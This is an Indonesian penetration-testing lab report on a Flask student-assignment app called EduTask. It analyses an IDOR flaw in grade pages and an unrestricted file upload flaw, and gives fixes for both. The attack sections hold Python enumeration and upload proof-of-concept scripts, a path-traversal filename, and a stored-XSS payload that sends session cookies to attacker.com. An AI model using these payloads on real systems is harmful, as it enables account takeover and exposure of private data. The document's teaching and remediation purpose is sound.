# DOKUMEN B — Laporan Keamanan (Security Report)
## Aplikasi EduTask — Analisis Celah & Panduan Eksploitasi

---

```
╔══════════════════════════════════════════════════════════════╗
║  KLASIFIKASI: UNTUK KEPERLUAN EDUKASI & LAB PENTEST SAJA    ║
║  Jangan gunakan teknik ini pada sistem tanpa izin tertulis.  ║
║  Penggunaan di luar konteks lab = pelanggaran hukum (UU ITE) ║
╚══════════════════════════════════════════════════════════════╝
```

---

## Ringkasan Eksekutif

| #  | Nama Celah                   | Severity | Lokasi                              | OWASP     |
|----|------------------------------|----------|-------------------------------------|-----------|
| 1  | Insecure Direct Object Reference (IDOR) | 🔴 HIGH | `/mahasiswa/grades/<id>` | A01:2021 |
| 2  | Unrestricted File Upload     | 🔴 CRITICAL | `/mahasiswa/submit/<id>` (POST) | A04:2021 |

---

═══════════════════════════════════════════════════════════════
## CELAH #1 — INSECURE DIRECT OBJECT REFERENCE (IDOR)
═══════════════════════════════════════════════════════════════

### 1.1 Deskripsi Teknis

**IDOR** (Insecure Direct Object Reference) adalah kerentanan access control di mana aplikasi mengekspos referensi langsung ke objek internal (misalnya ID di database) tanpa memverifikasi apakah pengguna yang sedang login **berhak mengakses** objek tersebut.

Dalam aplikasi ini, halaman detail nilai dapat diakses via URL:
```
GET /mahasiswa/grades/<submission_id>
```

Kode yang rentan (`app.py`, fungsi `view_grade`):
```python
# KODE RENTAN — Hanya filter berdasarkan submission_id
submission = conn.execute("""
    SELECT s.*, a.title as assignment_title, ...
    FROM submissions s ...
    WHERE s.id = ?
""", (submission_id,)).fetchone()

# TIDAK ADA cek: s.mahasiswa_id == session["user_id"]
```

Masalahnya: query hanya memeriksa `s.id = ?`, tanpa memverifikasi bahwa submission tersebut milik user yang sedang login.

---

### 1.2 Skenario Serangan

**Prasyarat:**
- Penyerang memiliki akun mahasiswa yang valid (contoh: `mhs003`)
- Penyerang mengetahui atau dapat menebak `submission_id` mahasiswa lain

**Langkah Eksploitasi Manual:**

```
1. Login sebagai mhs003 (mahasiswa Candra Wijaya)

2. Navigasi ke halaman "Nilai Saya"
   URL: http://localhost:5000/mahasiswa/my-grades

3. Perhatikan URL pada tombol "Lihat Detail":
   http://localhost:5000/mahasiswa/grades/5
   (contoh: submission_id = 5, milik mhs003 sendiri)

4. Ubah angka di URL secara manual:
   http://localhost:5000/mahasiswa/grades/1  ← milik mhs001
   http://localhost:5000/mahasiswa/grades/2  ← milik mhs002
   http://localhost:5000/mahasiswa/grades/3  ← milik mhs001 (tugas lain)

5. Aplikasi akan menampilkan nilai, feedback, dan nama file
   mahasiswa lain TANPA error atau redirect!
```

**Eksploitasi Otomatis dengan Python (Enumeration Script):**

```python
#!/usr/bin/env python3
"""
IDOR Enumeration Script — EduTask Lab
Hanya untuk keperluan edukasi di lab yang diizinkan.
"""
import requests

BASE_URL = "http://localhost:5000"
SESSION = requests.Session()

# Step 1: Login sebagai mahasiswa biasa
login_data = {"username": "mhs003", "password": "mahasiswa789"}
r = SESSION.post(f"{BASE_URL}/login", data=login_data)
print(f"[+] Login: {r.url}")

# Step 2: Enumerate submission IDs
print("\n[*] Enumerating submission IDs...")
found = []
for sub_id in range(1, 20):
    r = SESSION.get(f"{BASE_URL}/mahasiswa/grades/{sub_id}")
    if r.status_code == 200 and "Belum ada tugas" not in r.text:
        # Cari nama mahasiswa di response
        if "mahasiswa_name" in r.text or "submission.id" in r.text:
            print(f"  [!] submission_id={sub_id} — DATA TEREKSPOS!")
            found.append(sub_id)
        else:
            print(f"  [-] submission_id={sub_id} — tidak ditemukan")

print(f"\n[+] Total data terekspos: {len(found)} submission(s)")
print(f"    IDs: {found}")
```

**Dampak:**
- 🔴 Mahasiswa dapat melihat **nilai dan feedback** mahasiswa lain
- 🔴 Mahasiswa dapat melihat **nama file jawaban** mahasiswa lain (bocor nama file)
- 🔴 Melanggar **kerahasiaan data akademik** (FERPA / regulasi data pendidikan)
- 🟡 Dapat dikombinasikan dengan celah #2 untuk dampak lebih besar

---

### 1.3 Remediasi (Perbaikan)

**Solusi: Tambahkan filter `mahasiswa_id` pada query SQL**

```python
# KODE AMAN — Tambahkan AND s.mahasiswa_id = ?
@app.route("/mahasiswa/grades/<int:submission_id>")
@login_required
@mahasiswa_required
def view_grade(submission_id):
    conn = get_db()
    submission = conn.execute("""
        SELECT s.*, a.title as assignment_title, a.description,
               u.full_name as mahasiswa_name
        FROM submissions s
        JOIN assignments a ON s.assignment_id = a.id
        JOIN users u ON s.mahasiswa_id = u.id
        WHERE s.id = ?
          AND s.mahasiswa_id = ?   ← TAMBAHKAN INI
    """, (submission_id, session["user_id"])).fetchone()  ← parameter ke-2

    if not submission:
        flash("Data tidak ditemukan atau akses ditolak.", "warning")
        return redirect(url_for("mahasiswa_dashboard"))
    ...
```

**Kontrol tambahan yang direkomendasikan:**
1. **Gunakan UUID acak** sebagai submission ID alih-alih integer sekuensial — membuat enumeration jauh lebih sulit
2. **Terapkan Authorization middleware** yang memeriksa kepemilikan objek secara otomatis
3. **Catat (log) akses yang gagal** ke submission ID yang tidak dimiliki user
4. **Rate limiting** pada endpoint sensitif untuk mencegah enumeration massal

---

═══════════════════════════════════════════════════════════════
## CELAH #2 — UNRESTRICTED FILE UPLOAD
═══════════════════════════════════════════════════════════════

### 2.1 Deskripsi Teknis

**Unrestricted File Upload** terjadi ketika aplikasi menerima file yang diunggah pengguna **tanpa memvalidasi** tipe, ekstensi, konten, atau ukurannya. Celah ini dapat berujung pada **Remote Code Execution (RCE)** jika file yang diunggah dapat dieksekusi oleh server web.

Kode yang rentan (`app.py`, fungsi `submit_assignment`):
```python
# KODE RENTAN — Tidak ada validasi apapun
file = request.files["file"]
original_filename = file.filename

# Langsung disimpan ke disk tanpa validasi
saved_filename = f"sub_{session['user_id']}_{assignment_id}_{original_filename}"
file_path = os.path.join(app.config["UPLOAD_FOLDER"], saved_filename)
file.save(file_path)
```

Yang tidak dilakukan kode ini:
- ❌ Tidak memeriksa ekstensi file (`.php`, `.py`, `.sh`, dll.)
- ❌ Tidak memeriksa MIME type
- ❌ Tidak membatasi ukuran file
- ❌ Tidak menyanitasi nama file (path traversal risk)
- ❌ Tidak menyimpan file di luar web root yang terproteksi

---

### 2.2 Skenario Serangan

#### Serangan A: Upload File Berbahaya (Python Script)

Karena ini adalah aplikasi Flask (Python), server bisa dieksploitasi dengan mengunggah skrip Python berbahaya dan kemudian menjalankannya melalui endpoint lain (atau jika ada LFI/RCE terpisah).

**Langkah Eksploitasi:**

```
1. Login sebagai mhs001

2. Pergi ke "Upload Jawaban" pada tugas manapun

3. Buat file payload:
```

```python
# payload.py — Contoh payload sederhana (informational only)
import os, subprocess
result = subprocess.check_output("id && whoami && pwd", shell=True)
print(result.decode())
```

```
4. Upload file "payload.py" melalui form upload

5. Aplikasi menyimpan file di:
   uploads/submissions/sub_3_1_payload.py

6. Akses file via endpoint download:
   http://localhost:5000/uploads/sub_3_1_payload.py
   (Mengunduh file — tapi jika server salah konfigurasi, bisa tereksekusi)
```

#### Serangan B: Upload File `.html` untuk Stored XSS

```html
<!-- xss_payload.html -->
<script>
  // Mencuri cookie sesi
  fetch('http://attacker.com/steal?c=' + document.cookie);
  alert('XSS: Sesi Anda dicuri! Cookie: ' + document.cookie);
</script>
<h1>File "jawaban" tugas saya</h1>
```

```
1. Upload xss_payload.html

2. Ketika Dosen mengklik link file tersebut di halaman "Lihat Kiriman",
   browser Dosen mengeksekusi JavaScript payload.

3. Cookie sesi Dosen terkirim ke server penyerang.
   → Penyerang dapat mengambil alih akun Dosen (Session Hijacking)
```

#### Serangan C: Path Traversal via Nama File

```python
# Nama file berbahaya yang mengandung path traversal
filename = "../../app.py"  
# Bisa menimpa file aplikasi jika tidak ada sanitasi
```

**Script Eksploitasi Upload (Python):**

```python
#!/usr/bin/env python3
"""
Unrestricted File Upload PoC — EduTask Lab
Hanya untuk keperluan edukasi di lab yang diizinkan.
"""
import requests, os

BASE_URL = "http://localhost:5000"
SESSION = requests.Session()

# Login
SESSION.post(f"{BASE_URL}/login",
             data={"username": "mhs001", "password": "mahasiswa123"})

# Buat payload
payload_content = b"<script>alert('XSS via file upload!')</script>"
payload_filename = "jawaban_tugas.html"

# Upload ke tugas ID 1
files = {"file": (payload_filename, payload_content, "text/html")}
r = SESSION.post(f"{BASE_URL}/mahasiswa/submit/1",
                 files=files,
                 data={},
                 allow_redirects=True)

print(f"[+] Status: {r.status_code}")
print(f"[+] Redirect ke: {r.url}")

# Cek file tersimpan
r2 = SESSION.get(f"{BASE_URL}/uploads/sub_3_1_{payload_filename}")
print(f"[+] File aksesibel: {r2.status_code == 200}")
print(f"[+] Content-Type respons: {r2.headers.get('Content-Type')}")
```

**Dampak:**
- 🔴 **Stored XSS** → Session Hijacking akun Dosen
- 🔴 **Denial of Service** via upload file berukuran sangat besar (tidak ada batas ukuran)
- 🔴 **Path Traversal** via nama file berbahaya → overwrite file sistem
- 🟡 Potensi **Remote Code Execution** jika dikombinasikan dengan kerentanan lain

---

### 2.3 Remediasi (Perbaikan)

**Solusi Komprehensif:**

```python
import os
from werkzeug.utils import secure_filename

# ── 1. Daftar ekstensi yang diizinkan (whitelist) ──
ALLOWED_EXTENSIONS = {"pdf", "docx", "doc", "txt", "png", "jpg", "zip"}
MAX_FILE_SIZE_MB = 10

def allowed_file(filename):
    """Validasi ekstensi menggunakan whitelist."""
    return ("." in filename and
            filename.rsplit(".", 1)[1].lower() in ALLOWED_EXTENSIONS)

def validate_mime_type(file_stream):
    """Validasi MIME type menggunakan python-magic."""
    import magic
    allowed_mimes = {
        "application/pdf", "application/msword",
        "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
        "text/plain", "image/png", "image/jpeg", "application/zip"
    }
    mime = magic.from_buffer(file_stream.read(1024), mime=True)
    file_stream.seek(0)  # Reset stream
    return mime in allowed_mimes

@app.route("/mahasiswa/submit/<int:assignment_id>", methods=["POST"])
@login_required
@mahasiswa_required
def submit_assignment_safe(assignment_id):
    file = request.files.get("file")
    if not file or file.filename == "":
        flash("Pilih file untuk diunggah.", "danger")
        return redirect(request.url)

    # ── 2. Validasi ekstensi (whitelist) ──
    if not allowed_file(file.filename):
        flash(f"Tipe file tidak diizinkan. Gunakan: {', '.join(ALLOWED_EXTENSIONS)}", "danger")
        return redirect(request.url)

    # ── 3. Validasi MIME type ──
    if not validate_mime_type(file.stream):
        flash("Konten file tidak sesuai dengan ekstensinya.", "danger")
        return redirect(request.url)

    # ── 4. Sanitasi nama file (cegah path traversal) ──
    safe_name = secure_filename(file.filename)
    import uuid
    unique_name = f"{uuid.uuid4().hex}_{safe_name}"  # Nama unik acak

    # ── 5. Batasi ukuran file ──
    file.seek(0, os.SEEK_END)
    size_mb = file.tell() / (1024 * 1024)
    file.seek(0)
    if size_mb > MAX_FILE_SIZE_MB:
        flash(f"Ukuran file maksimal {MAX_FILE_SIZE_MB}MB.", "danger")
        return redirect(request.url)

    # ── 6. Simpan di luar web root (tidak bisa diakses langsung via URL) ──
    SAFE_UPLOAD_DIR = "/var/uploads_private/"  # Di luar folder static Flask
    file_path = os.path.join(SAFE_UPLOAD_DIR, unique_name)
    file.save(file_path)
    ...
```

**Kontrol tambahan yang direkomendasikan:**
1. **Simpan file di luar web root** — jangan pernah serve file langsung dari folder upload
2. **Gunakan nama file acak (UUID)** — jangan pernah gunakan nama file asli dari user
3. **Scan antivirus** pada file yang diunggah (ClamAV, dll.)
4. **Batasi ukuran** di level Flask (`MAX_CONTENT_LENGTH`) maupun nginx/Apache
5. **Content Security Policy (CSP)** header untuk mitigasi XSS dari file HTML

---

═══════════════════════════════════════════════════════════════
## MATRIKS RISIKO & PRIORITAS PERBAIKAN
═══════════════════════════════════════════════════════════════

| Celah | Likelihood | Impact | Risk Score | Prioritas |
|-------|-----------|--------|------------|-----------|
| IDOR (Nilai)          | Tinggi  | Sedang  | HIGH     | P1 — Perbaiki segera |
| Unrestricted Upload   | Tinggi  | Tinggi  | CRITICAL | P0 — Perbaiki ASAP   |

### Celah Tambahan yang Ditemukan (Bonus Observasi)

Selain 2 celah utama, terdapat beberapa kelemahan sekunder:

| # | Kelemahan | Severity | Catatan |
|---|-----------|----------|---------|
| 3 | Plaintext Password di Database | 🔴 HIGH | Password tidak di-hash (gunakan bcrypt/argon2) |
| 4 | Weak Secret Key | 🟡 MEDIUM | `supersecretkey123` mudah ditebak; gunakan `secrets.token_hex(32)` |
| 5 | SQL Injection Potensial | 🟡 MEDIUM | Query menggunakan parameterized `?` — sudah aman, tapi perlu audit menyeluruh |
| 6 | Debug Mode Aktif | 🟡 MEDIUM | `debug=True` mengekspos Werkzeug debugger interaktif di produksi |
| 7 | No CSRF Protection | 🟡 MEDIUM | Form tidak dilindungi CSRF token (gunakan Flask-WTF) |
| 8 | No Rate Limiting | 🟢 LOW | Brute force login tidak dibatasi |

---

## Referensi

- [OWASP IDOR](https://owasp.org/www-community/attacks/Insecure_Direct_Object_Reference)
- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [OWASP Top 10 2021 — A01 Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
- [OWASP Top 10 2021 — A04 Insecure Design](https://owasp.org/Top10/A04_2021-Insecure_Design/)
- [CWE-639: Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html)
- [CWE-434: Unrestricted Upload of File with Dangerous Type](https://cwe.mitre.org/data/definitions/434.html)

---

*Dokumen B — Laporan Keamanan v1.0 | EduTask Lab Edition*
*Dibuat untuk keperluan edukasi penetration testing — penggunaan di luar lab adalah tanggung jawab pengguna.*
